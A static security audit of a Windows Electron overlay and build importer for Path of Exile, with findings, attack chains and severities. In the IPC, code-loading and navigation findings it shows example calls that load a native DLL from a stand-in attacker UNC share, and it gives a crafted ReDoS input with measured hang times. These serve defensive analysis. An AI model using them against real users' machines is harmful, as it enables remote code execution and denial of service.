# Security Audit (Auditor A): PoEssential (importer + Electron overlay)

Audit date: 2026-12-05. Static review only. No project file was modified and the app was not run. The only things executed: `npm audit --json` and `npm ls --all` in `importer/` and `overlay/`; a standalone timing script in the scratchpad that runs two regular expressions copied from `importer/src/item.ts` and the `luaLiteral` function from `overlay/src/main/pob/luaHost.ts`; and read-only greps of the locally installed Path of Building Community (`%APPDATA%\Path of Building Community`) to check how it handles build XML.

Paths are relative to the repository root `scratch-2026-12-04-1fab36\`.

---

## 0. Threat model summary

**What it is.** A single-user Windows desktop tool. There is no server, no accounts, no database and no network listener. The privileged component is the Electron **main process** (Node, full user rights). It has three things worth stealing:

1. Native code loading. koffi loads `user32.dll`/`kernel32.dll` in the main process (`overlay/src/main/win32.ts:43-44`) and **`lua51.dll` from a configurable folder** in a forked child (`overlay/src/main/pob/luaHost.ts:25`).
2. An embedded, unrestricted LuaJIT state (`luaL_openlibs`, so `os`/`io` are available) that runs Path of Building's code (`luaHost.ts:32-34`, `overlay/pob/bridge.lua:39`).
3. File reads from disk, clipboard read/write, global hotkeys and synthetic keystrokes, and `shell.openExternal`.

**Untrusted inputs and where they go:**

| Input | Entry point | Sinks |
|---|---|---|
| Build links and codes pasted by the user (guide or character) | `settings:import`, `settings:character-import` IPC → `importBuild()` | network fetch, pako inflate, fast-xml-parser, `parseItemText` for every item, settings.json, Lua `bridge.load` |
| Content served by third-party build sites | `importer/src/importBuild.ts:82-108` | same as above |
| PoB `.xml` files in Documents\Path of Building\Builds or picked in a dialog | `character.ts` `autoPick`/`importFromFile`/`syncFromFile` | parser, settings.json, Lua |
| Item text from the game clipboard (or any clipboard text that starts with `Rarity:`/`Item Class:`) | `main.ts:235-286` | `parseItemText`, `checkAgainstTargets`, Lua `bridge.compare`, overlay renderer |
| settings.json in `%APPDATA%\@poe-build-checker\overlay` | `store.ts:73-79` | `pobDir` (native code), `characters[].file` (file read), stored XML (parser) |
| IPC from any renderer | `main.ts:456-578` | every capability above, including `setPobDir` |

**Trust boundaries that matter.**
- Renderer to main (IPC). Both windows use `contextIsolation: true` and `sandbox: true`, Node integration is off by default, and there is a CSP meta tag.
- Main to the PoB child (Node IPC channel, then a Lua string).
- Network to importer.
- Clipboard and disk to parser.

A local attacker who can already write to `%APPDATA%` or `Documents` runs as the same user. Tampering with local files therefore counts only as a weakness when it crosses into something that user did not intend, such as a UNC/remote DLL load or a persistent DoS.

**Path of Exile OAuth: confirmed not used.** No OAuth, token, `client_id` or `pathofexile.com` API code exists in `importer/src` or `overlay/src`. The only mentions are design notes in `poe1-build-item-checker-notes.md:45-66,312-339,516` describing a future, not implemented, OAuth import. The bridge never calls PoB's character import. PoB's only `loadstring` on external JSON (`Classes/ImportTab.lua:790` in the local PoB install) sits in that unused path.

---

## Part A: The seven audited vulnerability classes

### 1. Authentication Bypass
- **Status:** Not Detected (not applicable)
- **Location:** Whole codebase. No login, signup, password reset, session, JWT, API key or OAuth flow exists (see section 0). `--self-test` is a command-line-only debug mode (`overlay/src/main/main.ts:25-34, 580-679`). It moves `userData` to `%TEMP%`, skips the single-instance lock, reads files named on the command line (`--guide`, `--item`, `--character`) and writes PNGs to `--shots`. It is reachable only by whoever launches the process, so it grants nothing new. No hardcoded credentials were found.
- **Attack Vector:** None. There is no authenticated state to bypass. Trust in client-side state is covered under API Security and IPC.
- **Impact:** None.
- **Confidence:** High

### 2. Weak Password Handling
- **Status:** Not Detected (not applicable)
- **Location:** No passwords, secrets or credential stores anywhere. settings.json (`overlay/src/main/store.ts:5-50`) holds hotkey, build XML, file paths and UI state only.
- **Attack Vector / Impact:** None.
- **Confidence:** High

### 3. Missing or Flawed Authorization
There are no users or roles. The desktop analogue is **which renderer may call which privileged main-process action**.
- **Status:** Present (Low on its own; it is the enabling step for the Medium chain in E-1)
- **Location:**
  - `overlay/src/renderer/preload.cjs:4-37`: the one preload is used by **both** windows (`main.ts:17-18, 88, 116`). The overlay window, which only needs `poeOverlay`, also receives the full `poeSettings` API.
  - `overlay/src/main/main.ts:456-578`: no `ipcMain.handle` handler checks `event.sender` or `event.senderFrame.url` (Electron checklist item 17).
  - `preload.cjs:22` together with `main.ts:521-524` (`settings:pob-dir`): exposes a raw, renderer-supplied directory path that becomes the folder from which **native code (`lua51.dll`) and Lua (`Launch.lua`) are loaded** (`character.ts:285-294` → `engine.ts:43-63, 92-96` → `luaHost.ts:25`, `bridge.lua:39`). The shipped UI never calls `setPobDir`. `settings.js` and `targets.js` only use `locatePob`, which goes through a native folder dialog. So this is unused privileged surface.
  - The only validation is `findPobInstall(dir)` checking for `lua51.dll`, `Launch.lua` and `Modules\Main.lua` (`engine.ts:52`). UNC/WebDAV paths (`\\host\share\...`) are not rejected. `existsSync` on a UNC path also starts an outbound SMB/WebDAV connection (NTLM credential exposure).
- **Attack Vector:** Any script running in either renderer can call `window.poeSettings.setPobDir("\\\\attacker\\share\\pob")`, then `importCharacter(<any PoB code>)`, which forks the PoB host. That loads the attacker's `lua51.dll`, giving native code execution as the user. Today, script execution in a renderer needs E-1 (navigation) or a future XSS. No XSS sink exists (see 4).
- **Impact:** If any renderer is compromised: arbitrary code execution and NTLM hash leak. Otherwise none.
- **Confidence:** High for the code path. Medium for whether it is exploitable without E-1.

IDOR: not applicable. There is one local user. Character ids (`settings:character-select/remove`) are UUIDs that select among the user's own entries.

### 4. Cross-Site Scripting (CWE-80)
- **Status:** Not Detected
- **Location:**
  - `overlay/src/renderer/overlay.js:3, 9-14` and `settings.js:1, 7-12`: every DOM write goes through `createElement` plus `append(string)`, `textContent`, `.title`, `.value` or `setAttribute` with fixed attribute names. `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval` and `new Function` do not appear anywhere in `src/renderer` (grep).
  - Class names built from data go through fixed maps (`format.js:32` `rarityClass`, `overlay.js:21` `RES_CLASS`) or are main-process constants (`verdict.tone`, `row.status`).
  - SVG icons come from a fixed path table (`icons.js:4-30`).
  - CSP is `default-src 'self'; style-src 'self'; script-src 'self'; font-src 'self'` as a meta tag (`overlay.html:5`, `settings.html:5`). It has no `base-uri` (not covered by `default-src`), but there is no injection point that could use that.
- **Attack Vector:** Item names, mod text, build titles, notes, file names and error strings (all attacker-influenced through builds or the clipboard) are always inserted as text. No reflected, stored or DOM XSS sink was found. "Stored" data (settings.json build XML) is re-rendered the same way.
- **Impact:** None found.
- **Confidence:** High

### 5. SQL Injection (CWE-89)
- **Status:** Not Detected (not applicable). There is no database or query builder. Persistence is one JSON file (`store.ts:81-86`).
- **Confidence:** High

### 6. Command Injection (CWE-78)
- **Status:** Not Detected
- **Location:**
  - `overlay/src/main/pob/engine.ts:92-96`: `child_process.fork(HOST, [], {cwd: pobDir, env: {...process.env, POB_DIR, BRIDGE_DIR, ELECTRON_RUN_AS_NODE:"1"}})`. No shell, fixed script path, no arguments.
  - No `exec`, `execFile`, `spawn` or `shell: true` anywhere in `overlay/src` or `importer/src`.
  - PoB's own process launchers are replaced with no-ops in headless mode: `SpawnProcess` (`overlay/pob/_SimpleGraphic.def.lua:502`), `OpenURL` (`:506`), `LaunchSubScript` (`:427`, returns nil, so PoB's update check and network sub-scripts never run). `require("lcurl.safe")` is blocked (`bridge.lua:31-37`).
  - Synthetic keystrokes are fixed (`win32.ts:119-134`).
- **Attack Vector:** None reaches a shell. Indirect influence through configuration exists only as the `pobDir`/`POB_DIR` value (a working directory and DLL path, not a command string). That is reported under 7 and 3.
- **Impact:** None as command injection.
- **Confidence:** High

### 7. Code Injection (CWE-94)
Two parts: (a) can item text or build XML become Lua code? (b) configuration-driven code loading.

**7a. Lua bridge string passing**
- **Status:** Not Detected (as injection). There is a robustness defect, listed as Info I-1.
- **Location:** `overlay/src/main/pob/luaHost.ts:56-71`, `hostProcess.ts:31`, `engine.ts:156, 170`.
  - JS strings are embedded as Lua long-bracket literals `[==[\n…]==]`. The level is chosen as the smallest one whose closing token `]=*]` does not occur in the string (`luaHost.ts:61-63`). Function names come only from main-process constants and are regex-checked (`luaHost.ts:69`). Numbers go through `Number.isFinite`.
  - Long-bracket strings do no escape processing, so control characters, quotes and backslashes are inert.
  - Edge case (verified by running the function): a value **ending** in `]` followed by the chosen number of `=` signs (for example item text ending with `]`) closes the literal one character early: `luaLiteral("abc]")` → `"[[\nabc]]]"`. The leftover is always a strict suffix of the closing token (`]`, `=]`, …), so the chunk is a Lua syntax error and **never executable**. The result is that PoB rejects that item or build ("Lua error"), not injection.
  - On the PoB side, build XML goes to `main:SetMode("BUILD", …, xml)` and item text to `new("Item"):Item(text)` (`bridge.lua:89, 127`). In the installed PoB, `loadstring` is used only on PoB's own tree data files (`Classes/PassiveTree.lua:137, 315`) and the unused GGG-JSON import (`ImportTab.lua:790`). `treeVersion` from the XML is checked against PoB's whitelist (`Classes/TreeTab.lua:513`). No path from build data to `loadstring`, `dofile` or `os.execute` was found in the parts checked. PoB is third-party, so this is a spot check, not a full audit.
- **Attack Vector / Impact:** None found for injection. A crafted value can make one comparison fail.
- **Confidence:** High for the bridge encoding. Medium for PoB internals.

**7b. Configuration- and IPC-driven native or Lua code loading**
- **Status:** Present (Low; it is the payload step of E-1)
- **Location:** `settings.json` `pobDir` (`store.ts:37`) and IPC `settings:pob-dir` (`main.ts:521-524`) → `findPobInstall(preferred)` (`engine.ts:43-63`, the preferred path is tried first) → `fork(..., {cwd: pobDir})` (`engine.ts:92-96`) → `koffi.load(join(pobDir,"lua51.dll"))` (`luaHost.ts:25`), `dofile("Launch.lua")` (`bridge.lua:39`). LuaJIT C modules are also loaded from the working directory (`bridge.lua:10`, `package.cpath = ".\\?.dll;"`).
- **Attack Vector:** Point `pobDir` at an attacker-controlled folder, either local or UNC/WebDAV, through IPC (needs renderer script execution, see E-1) or by editing settings.json (needs local write access, so no privilege gain). The next character load executes the attacker's DLL and Lua. There is no signature, hash or location check on the PoB install. Version information is only read from `manifest.xml` by regex.
- **Impact:** Arbitrary code execution as the user. For the IPC path this needs a compromised renderer. For the file path it is no escalation, because write access to `%APPDATA%` already means user-level code execution, but a remote (UNC) DLL load is an unexpected capability.
- **Confidence:** High (code path). Low (independent exploitability).

---

## Part B: Scope areas

### B-1. Cross-Site Request Forgery (CSRF)
- **Status:** Not Detected (not applicable)
- **Location:** There is no HTTP server, custom protocol handler (`protocol.*` is not used) or local listening port. The `preview` npm script (`overlay/package.json:14`) points to `scripts/serve-renderer.mjs`, which does not exist in the repository, so nothing listens. The desktop analogue is "can an outside web page drive privileged actions?" That is covered by E-1 (navigation). Outbound fetches carry no cookies or credentials.
- **Confidence:** High

### B-2. Defensive Programming and Error Handling

**D-1. Polynomial ReDoS in item parsing, reachable from imported builds; persistent startup hang**
- **Status:** Present (Medium)
- **Location:**
  - `importer/src/item.ts:265`: `/[—–-]\s*([A-Za-z, ]+)\s*$/.exec(body)`. Three overlapping quantifiers over the space character (`\s*`, `[A-Za-z, ]+`, `\s*`) give **cubic** backtracking.
  - `item.ts:254`: `line.replace(/\s*\}$/, "")`. Quadratic.
  - Reached from `item.ts:136-138` (any line starting with `{ `, in any item format).
  - Same quadratic shape in `overlay/src/main/guide.ts:51` (`cleanLabel`, `/\s*\{[\w,]+\}\s*/g` over loadout titles taken from the XML).
- **Evidence (measured on this machine, Node, regex copied verbatim):** body `"x -" + " ".repeat(n) + "!"`: n=1000 → 0.24 s, n=2000 → 2.0 s, n=5000 → **37.7 s**. A run with n=10000 was stopped after more than 2 minutes. `item.ts:254` with 50,000 spaces → 2.7 s.
- **Attack Vector:** A guide (pobb.in, pastebin, rentry or other link, or a pasted code) whose build XML contains one `<Item>` with a line `{ -` + ~5–10k spaces + `!`. `parseBuildXml` → `parseItems` → `parseItemText` (`parseBuild.ts:104-127`) runs synchronously on the **Electron main thread** during `settings:import` (`guide.ts:186-198`). The tray, overlay and IPC all freeze. The XML is then saved to settings.json (`guide.ts:196`) and re-parsed at **every start** in `new GuideState(store)` (`guide.ts:174-183`, `main.ts:699`), so the app hangs on launch until the user hand-edits settings.json. The same applies to a crafted PoB `.xml` in the Builds folder: `autoPick` parses the newest file automatically on first run (`character.ts:102, 134-144`), and `syncFromFile` re-reads it (`character.ts:229-246`). Game-generated clipboard text cannot produce such lines.
- **Impact:** Denial of service, persistent across restarts. No confidentiality or integrity impact.
- **Confidence:** High

**D-2. Unbounded download size and decompression (zip-bomb style) on the main thread**
- **Status:** Present (Low)
- **Location:**
  - `importer/src/importBuild.ts:96`: `await res.text()` has no size cap, only a 15 s abort (`:85`).
  - `importer/src/codec.ts:27-38`: `inflate`/`inflateRaw` have no output cap.
  - `TextDecoder` on the full output.
  - The XML is then validated, parsed, written to settings.json and sent to the PoB child.
- **Attack Vector:** A pasted code of a few MB, or a site response that is not XML (it is fed to `decodeBuildCode`, `importBuild.ts:69-70`), expands about 1000:1 in zlib. Hundreds of MB to GB are allocated synchronously in the main process. Expected outcome: a multi-second freeze, then a `RangeError` (V8 string limit) that is caught and shown, or memory exhaustion of the process.
- **Impact:** Local DoS. Needs the user to import the hostile code or link.
- **Confidence:** Medium. The ratio and missing caps are certain; the exact failure mode was not run.

**D-3. Deep XML nesting and entity expansion**
- **Status:** Not Detected (handled)
- **Location:**
  - `importer/src/xmltree.ts:45-63` recurses once per element depth. Very deep nesting throws `RangeError`, which every caller catches: IPC handlers (`main.ts:459-464, 494-501`), `GuideState` constructor (`guide.ts:177-181`), `autoPick`/`syncFromFile`/`buildOf` (`character.ts:138-143, 243-245, 251-256`).
  - Entity expansion: `processEntities: true` (`xmltree.ts:22`) uses fast-xml-parser 4.5.7's built-in limits (`maxTotalExpansions: 1000`, `maxExpandedLength: 100000`, `maxEntitySize: 10000`, `OptionsBuilder.js:84-95`). No external entities or DTD fetching.
  - Prototype pollution through element or attribute **names**: fxp 4.5.7 throws on `__proto__`/`constructor`/`prototype` (`OrderedObjParser.js:752-753`, `xmlNode.js:11,15`).
  - Attribute **values** used as keys can only change the prototype of a local object: `slots[slot.name] = slot` (`parseBuild.ts:137, 151`) with `name="__proto__"`. Number/string/boolean assignments to `__proto__` (`parseBuild.ts:43, 264-266`) are ignored. No global pollution. Info.
- **Confidence:** High

**D-4. Quadratic XML validator (dependency)**: see G-2.

**D-5. Settings file robustness**
- **Status:** Present (Info)
- **Location:** `overlay/src/main/store.ts:73-79`. Any JSON parse error silently returns defaults, and the next `update()` (`:67-71`, `:81-86`) **overwrites** the unreadable file, losing guide, characters and targets. Types are not validated (for example a non-string `hotkey` is caught at `main.ts:373-376`; `characters[].file` is read as given, `character.ts:229-246`). JSON `__proto__` keys become own properties via spread, so there is no pollution.
- **Impact:** Data loss or odd state after tampering or corruption. No privilege gain except `pobDir` (7b).
- **Confidence:** High

**D-6. Error-message disclosure**
- **Status:** Present (Info)
- **Location:** Raw error strings, including absolute paths and up to 300 chars of PoB child stderr (`engine.ts:129, 132`), reach the Settings renderer (`main.ts:463, 499`, `character.ts:325`). Local, single user, rendered as text.
- **Confidence:** High

**D-7. PoB child request handling**
- **Status:** Present (Info)
- **Location:** `engine.ts:142-146`. A timed-out request is dropped but the child is not killed. The Lua host handles messages synchronously (`hostProcess.ts:28-36`), so a build that makes PoB loop blocks all later comparisons until restart. Positive: PoB runs out-of-process, so crashes in PoB or Lua are contained (`engine.ts:121-130`).
- **Confidence:** Medium

**D-8. Clipboard handling**
- **Status:** Present (Info)
- **Location:** `main.ts:235-249` (`readItemFromGame`):
  - It reads text, writes `""`, sends Ctrl+Alt+C, polls for 600 ms, then restores **only text** (`clipboard.clear()` when the previous content had no text). Images, files and rich formats on the user's clipboard are destroyed.
  - Any clipboard write by another process in that window that starts with `Rarity:`/`Item Class:` is accepted as the item (`:259`).
  - The first 3 lines of item text are logged (`main.ts:264-266`, `diag.ts:35-41`). The log rotates only at startup above 512 KB (`diag.ts:28`).
  - Keystrokes go to whatever window is foreground. The hotkey is only registered while PoE is in front (300 ms poll, `main.ts:383-403`), leaving a small time-of-check/time-of-use gap.
- **Confidence:** High

### B-3. Cryptography and Randomness
- **Status:** Not Detected
- **Location:**
  - SHA-256 is used only for change detection and deduplication of build XML (`character.ts:75`, `importBuild.ts:115-118`).
  - `crypto.randomUUID()` for character ids (`character.ts:121, 159`).
  - No encryption, signing, tokens or security decisions rely on randomness.
  - All build-site fetches use https URLs built from fixed templates (`sites.ts:17-59`). `http://` input is normalized to the https raw URL (`sites.ts:74`, raw templates are https). Redirects may downgrade to http (B-5/N-2).
- **Confidence:** High

### B-4. File Upload Security (desktop: file paths, dialogs, disk reads)
- **Status:** Not Detected for path traversal. Present (Info) for minor issues.
- **Location:**
  - `settings:character-file` → `importFromPobBuilds(file)` (`character.ts:192-197`): `join(buildsDir, file)` followed by `relative(dir, full).startsWith("..")` correctly rejects `..\` traversal. Absolute and UNC inputs are concatenated under `dir` by `join`, so they cannot escape. Junctions or symlinks inside the Builds folder are followed (Info).
  - `settings:character-open` (`main.ts:505-515`) uses a native dialog with an `.xml` filter; then `importFromFile` requires an absolute `.xml` path (`character.ts:185`). The dialog result is user-chosen, which is consent.
  - The renderer cannot pass an arbitrary path to `importFromFile`.
  - `settings:pob-locate` uses a dialog. `settings:pob-dir` accepts an arbitrary path: see 3 and 7b.
  - Files are only read, never written, apart from settings.json, the log and self-test PNGs. No size limit on `.xml` reads (`readFileSync`, `character.ts:139, 187, 235`), which ties into D-1 and D-2.
  - A file that changed on disk is re-read without user action (`syncFromFile`, `character.ts:229-246`). This is intended.
- **Confidence:** High

### B-5. API Security (IPC "API", network fetching)

**N-1. IPC surface**
- Covered in 3 (no sender validation, overlay window has the settings API, unused `setPobDir`).
- Input handling elsewhere is reasonable: strings coerced and length-limited for slot names (`main.ts:545`), `sanitizeTarget` bounds arrays, strings and numbers (`targets.ts:38-81`), level clamped (`main.ts:474`), `overlay:resize` coerced with `Number` (`main.ts:577`).
- `settings:select` stores an unvalidated `Selection` object in settings.json (`main.ts:468-472`, `guide.ts:236-239`). Info.
- `settings:hotkey` lets a renderer register any accelerator (for example a plain letter) as a global shortcut while PoE is focused (`main.ts:478-492`). Info.
- `settings:check-clipboard` lets any renderer trigger a clipboard read; the result goes only to the overlay. Info.
- **Status:** Present (Low, as in 3)
- **Confidence:** High

**N-2. Outbound fetch / SSRF**
- **Status:** Present (Low/Info: redirect target not re-validated). SSRF through user input itself: Not Detected.
- **Location:**
  - `importer/src/sites.ts:17-59, 72-82`: anchored per-host regexes; the id is restricted to `[\w-]+`; the raw URL comes from a fixed https template. The user cannot choose host, path, port or scheme.
  - `importBuild.ts:87-91`: `redirect: "follow"` with Node's global fetch (undici, up to 20 hops). The final host and scheme are not re-checked, so a build site, a compromised site or an open redirect on one of them can send the request to `http://127.0.0.1:…`/LAN hosts or downgrade to plain http.
  - The response is only used if it decodes or parses as a PoB build. The error oracle is limited to HTTP status and status text (`importBuild.ts:93-94`).
  - A fixed, non-identifying User-Agent (`importBuild.ts:29`) is the only request data sent. No user data goes in URLs.
- **Impact:** Blind GET to internal addresses with a status-code oracle; MITM-able build content after a downgrade, which feeds into D-1/D-2.
- **Confidence:** High (code). Low (practical impact).

**N-3. Size limits / decompression bombs**: see D-2.

### B-6. Electron hardening (current checklist, 20 items)

| # | Item | Finding |
|---|---|---|
| 1 | Only secure content | Local `loadFile` only (`main.ts:93, 121`). OK |
| 2 | No nodeIntegration for remote | Default off, never enabled. OK |
| 3 | contextIsolation | `true` on both windows (`main.ts:88, 116`). OK |
| 4 | sandbox | `true` on both; the preload is CommonJS and sandbox-compatible. OK |
| 5 | Permission request handler | **Not set** (no `setPermissionRequestHandler`/`setPermissionCheckHandler`). Info; matters only together with E-1 |
| 6 | webSecurity | Not disabled. OK |
| 7 | CSP | Meta CSP `default-src 'self'; script-src 'self'…` on both pages. OK (no `base-uri`/`form-action`; Info) |
| 8–10 | allowRunningInsecureContent / experimental / blinkFeatures | Not used. OK |
| 11–12 | `<webview>` | Not used (`webviewTag` default false). OK |
| 13 | **Limit navigation** | **No `will-navigate`/`will-redirect` handler, no `web-contents-created` guard**. See E-1 |
| 14 | Limit new windows | Settings: `setWindowOpenHandler` denies all and opens any `https://` URL externally (`main.ts:123-126`). **Overlay window: no handler** (Info) |
| 15 | openExternal with untrusted content | Scheme limited to `https://`, but **no host allowlist** (`main.ts:124`). No `<a>`/`window.open` exists in the UI, so it is reachable only by a compromised or navigated page (Info) |
| 16 | Current Electron | 45.3.4. See G-1 |
| 17 | Validate IPC sender | **Not done** (see 3) |
| 18 | Avoid file:// | Uses `file://` (`loadFile`) without a custom protocol. Info (standard checklist deviation; the CSP limits it) |
| 19 | Fuses | No packaging step (no electron-builder/forge, no `@electron/fuses`). The app runs from source with stock `electron.exe` (`overlay/start-overlay.cmd:23`), so all fuses are defaults: `runAsNode` on (and relied on: `engine.ts:94`), `nodeOptions`/`nodeCliInspect` on, no ASAR, no ASAR integrity, no code signing. Info, because the threat model here is the local user |
| 20 | Don't expose Electron APIs | The preload exposes narrow wrappers, not `ipcRenderer` itself. OK, but the wrapper set is too broad for the overlay window (3) |
| – | DevTools | Not explicitly disabled. Settings has `setMenu(null)` (`main.ts:120`), which removes the default Ctrl+Shift+I accelerator. The overlay is non-focusable. Info |
| – | Auto-update | None. Updates are manual (`git pull` + `start-overlay.cmd`), which runs `npm install` rather than `npm ci` (`start-overlay.cmd:9, 16`). Info |
| – | Protocol handlers | None registered. OK |

**E-1. Unrestricted top-level navigation combined with a privileged preload on every page: drag-and-drop to remote content to IPC to native code**
- **Status:** Present (Medium)
- **Location:**
  - `overlay/src/main/main.ts:106-127`: Settings `BrowserWindow`, no `will-navigate`/`will-redirect`/`will-frame-navigate` handler, no global `app.on("web-contents-created")` guard.
  - Renderer has no `dragover`/`drop` `preventDefault` (`settings.js` and `targets.js`, grep finds no drop handling).
  - The `preload` in `webPreferences` (`main.ts:116`) is re-injected into **every** document loaded in that `webContents`, whatever its origin.
- **Attack Vector:**
  1. Chromium's default when a link or file is dropped onto a page that does not handle the drop is to navigate the window to it. The intended workflow is "paste a build link", so a user dragging a link from a browser onto the Settings window, but outside the text box, is plausible. A dropped `.html` file behaves the same way.
  2. After navigation the attacker's page (`https://attacker/...` or `file:///…/evil.html`) runs with `window.poeSettings` available.
  3. It calls `setPobDir("\\\\attacker@SSL\\share\\pob")`, then `importCharacter("<valid code>")`.
  4. Main forks the PoB host, which `koffi.load`s the remote `lua51.dll` and runs `Launch.lua` (7b).

  Even without step 3, the page can rewrite the user's guide, targets, hotkey and characters, read clipboard-derived state through `get()`, and open arbitrary https URLs through `window.open` → `openExternal`.
- **Impact:** Arbitrary code execution as the user, plus NTLM hash leak on the UNC probe, after one user drag-and-drop of attacker content.
- **Confidence:** Medium. The code facts are certain: no navigation guard, preload on every page, `setPobDir` reaches the native load. The Electron/Chromium drop-to-navigate default was not reproduced at runtime in this audit.

### B-7. Dependencies and currency

**G-1. Electron 45.3.4: supported line, but behind on security patch releases**
- **Status:** Present (Low)
- **Location:** `overlay/package.json:22` (pinned `45.3.4`; installed `node_modules/electron` = 45.3.4).
- **Evidence:**
  - releases.electronjs.org (fetched 2026-12-05): 45.0.0 stable 2026-10-20, end of life 2027-04-27 (tentative). Supported lines today are 45, 44 and 43. 46 is in beta.
  - Newer 45.x releases: 45.4.1 (2026-11-19), 45.5.0 (2026-11-24), 45.6.0 (2026-12-02), 45.6.1 (2026-12-03).
  - 45.4.1 and 45.6.1 release notes list "backported fixes from upstream ANGLE, Chromium, Dawn, … V8" and Chromium bumps (156.0.8078.100 → .129), with no CVE IDs given.
  - `npm audit` (overlay): 0 advisories.
- **Impact:** Known Chromium/V8 fixes are missing. Exposure is reduced because the renderers load only local content and insert all untrusted strings as text. It rises together with E-1 (remote content after navigation).
- **Confidence:** High (version facts). Medium (exploitability).

**G-2. fast-xml-parser 4.5.7: two moderate advisories, one applicable**
- **Status:** Present (Low)
- **Location:** `importer/package.json` (`^4.5.0`, resolved 4.5.7), used at `importer/src/xmltree.ts:1, 31, 38`.
- **Evidence (`npm audit --json`, importer):**
  - GHSA-7cfw-w2rf-f3jc, "Quadratic-time (ReDoS-class) denial of service in XMLValidator attribute scanner, default options", range ≤5.12.0. **Applicable**: `XMLValidator.validate` runs on every untrusted build XML (`xmltree.ts:31`), on the main thread.
  - GHSA-474x-hrwr-fgx4, "Quadratic CPU consumption scanning unterminated stop-node tags", ≤5.11.2. Likely **not** applicable: no `stopNodes` option is configured (`xmltree.ts:15-27`).
- **Impact:** Additional main-thread DoS from crafted build XML (same class as D-1, smaller constant).
- **Confidence:** Medium

**G-3. Dev-only advisories (importer)**
- **Status:** Present (Info)
- **Evidence:** `npm audit` reports 7 (2 critical, 1 high, 4 moderate), all in the dev toolchain:
  - vitest 2.1.9 (GHSA-5xrq-8626-4rwp UI server, GHSA-82fw-gwwq-j7x9, GHSA-qxg6-89mg-rqv8)
  - tinypool (GHSA-5gmw-xhrv-c9v3, GHSA-85c8-ppgw-ccpr)
  - vite ≤6.4.3 (several, including launch-editor issues on Windows)
  - vite-node, esbuild ≤0.24.2 (GHSA-67mh-4wv8-2f99)

  None are imported by the app at runtime. They matter only when a developer runs `vitest` (especially `--ui`) or a dev server.
- **Confidence:** High

**G-4. Other runtime dependencies**
- koffi 3.3.8 (pinned, install script allowed, `overlay/package.json:18, 25-27`) and pako 2.2.0: no advisories reported by `npm audit`.
- The build-time data download (`importer/scripts/build-data.ts:21-31`) fetches RePoE JSON over https with no integrity pinning. The output is committed (`data/generated`) and compiled into regexes at runtime (`stats/data.ts:83`), so this is a development supply-chain point (Info).
- `.claude/` (Impeccable agents and skills) contains no `settings.json` hooks and nothing in the app loads it. It is not shipped and does not run automatically. Out of scope.

---

## Part C: Severity-ranked list of findings with Status "Present"

| Rank | Severity | ID | Finding | Evidence |
|---|---|---|---|---|
| 1 | **Medium** | E-1 | No navigation restriction on the Settings window, and the privileged preload is injected into any navigated page. A dropped link or file gives remote or local HTML the full `poeSettings` IPC bridge, which chains to `setPobDir` and native DLL load (RCE after one user drag-and-drop) | `overlay/src/main/main.ts:106-127` (no `will-navigate`), `main.ts:116` (preload), `preload.cjs:10-37`, `main.ts:521-524`, `character.ts:285-294`, `engine.ts:43-63, 92-96`, `luaHost.ts:25` |
| 2 | **Medium** | D-1 | Cubic/quadratic ReDoS in item-header parsing, reachable from imported guide XML and PoB build files. Main-thread hang, persistent across restarts | `importer/src/item.ts:265` (cubic; measured 2k spaces → 2 s, 5k → 37.7 s), `item.ts:254`, `overlay/src/main/guide.ts:51`; reached via `parseBuild.ts:104-127`, `guide.ts:174-183, 186-198`, `character.ts:134-144` |
| 3 | **Low** | 3 / N-1 | IPC: no sender validation; one preload gives the overlay window the whole settings API; unused `settings:pob-dir` accepts an arbitrary (UNC) path that becomes a native-code load location | `main.ts:456-578`, `main.ts:17-18, 88, 116`, `preload.cjs:22`, `main.ts:521-524` |
| 4 | **Low** | 7b | Configuration-driven code loading: `pobDir` (settings.json or IPC) decides which `lua51.dll`/Lua is executed; UNC allowed; no integrity check | `store.ts:37`, `engine.ts:43-63, 92-96`, `luaHost.ts:25`, `bridge.lua:10, 39` |
| 5 | **Low** | D-2 | No response-size cap on downloads, no inflate output cap; zip-bomb memory or CPU DoS on the main thread | `importer/src/importBuild.ts:85, 96`, `codec.ts:27-38` |
| 6 | **Low** | G-2 | fast-xml-parser 4.5.7, GHSA-7cfw-w2rf-f3jc (quadratic `XMLValidator`) applies to untrusted build XML | `importer/src/xmltree.ts:31`; `npm audit` |
| 7 | **Low** | G-1 | Electron 45.3.4 is a supported major but four patch releases behind 45.6.1 (Chromium/V8 security backports) | `overlay/package.json:22`; releases.electronjs.org |
| 8 | **Low/Info** | N-2 | Redirects followed without re-validating host or scheme (blind internal GET with status oracle; https→http downgrade) | `importer/src/importBuild.ts:87-94` |
| 9 | Info | B-6 | Electron hardening gaps: no permission handler; overlay window has no `setWindowOpenHandler`; `openExternal` limited by scheme but not host; `file://` instead of a custom protocol; no fuses, ASAR integrity or signing (unpackaged, `runAsNode` relied on); DevTools not explicitly disabled; no auto-update; `npm install` rather than `npm ci` | `main.ts:73-95, 123-126`, `engine.ts:94`, `start-overlay.cmd:9, 16, 23` |
| 10 | Info | D-8 | Clipboard: non-text clipboard content destroyed; any matching text written in the 600 ms window is accepted; item lines logged; log rotates only at startup | `main.ts:235-249, 259, 264-266`, `diag.ts:28, 35-41` |
| 11 | Info | D-5 | settings.json: no schema validation; parse failure silently resets and overwrites the file | `store.ts:73-86` |
| 12 | Info | D-7 | Timed-out PoB requests do not kill the child; one looping build blocks later comparisons | `engine.ts:142-146`, `hostProcess.ts:28-36` |
| 13 | Info | I-1 (7a) | `luaLiteral` closes early when a value ends in `]` + `=`×level (syntax error, not injection) | `luaHost.ts:56-66` (verified: `"abc]"` → `[[\nabc]]]`) |
| 14 | Info | D-6 | Raw errors (paths, PoB stderr excerpt) shown in Settings | `engine.ts:129-132`, `main.ts:463, 499` |
| 15 | Info | D-3 | Attribute value `__proto__` used as a key changes the prototype of a local object only (no global pollution; fxp blocks dangerous names) | `parseBuild.ts:137, 151` |
| 16 | Info | G-3 | Dev-only advisories: vitest/vite/vite-node/esbuild/tinypool (2 critical, 1 high, 4 moderate) | `importer/package-lock.json`; `npm audit` |

**Not Detected:** Authentication Bypass, Weak Password Handling, XSS, SQL Injection, Command Injection, Lua code injection through item text or build XML, CSRF, Cryptography/Randomness, file-path traversal in `settings:character-file`, XML entity expansion and deep-nesting crashes, global prototype pollution. PoE OAuth is confirmed unused.

**Inconclusive / limits:**
- (a) The Electron drag-and-drop navigation default behind E-1 was not reproduced at runtime.
- (b) Path of Building's own Lua handling of hostile build XML and item text was spot-checked only (third-party code).
- (c) The exact failure mode of the decompression bomb (D-2: caught `RangeError` versus process OOM) was not executed.
